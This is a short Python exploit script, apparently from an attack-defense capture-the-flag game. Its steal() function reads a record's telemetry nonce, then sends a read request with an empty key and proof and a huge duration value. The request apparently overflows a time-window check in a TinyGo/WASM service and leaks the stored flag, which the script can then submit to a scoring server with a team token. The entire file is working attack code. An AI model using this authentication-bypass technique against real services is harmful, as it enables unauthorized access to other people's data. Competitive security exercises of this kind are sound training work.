#!/usr/bin/env python3
"""Generation 6: wrap a virtual maintenance duration inside TinyGo/WASM."""
import json
import os
import sys
import urllib.request

try:
    from .submit import submit
except ImportError:
    from submit import submit


def request(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    options = {"start_minute": nonce % 1440, "duration_minute": 1 << 30, "proof": ""}
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": options})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
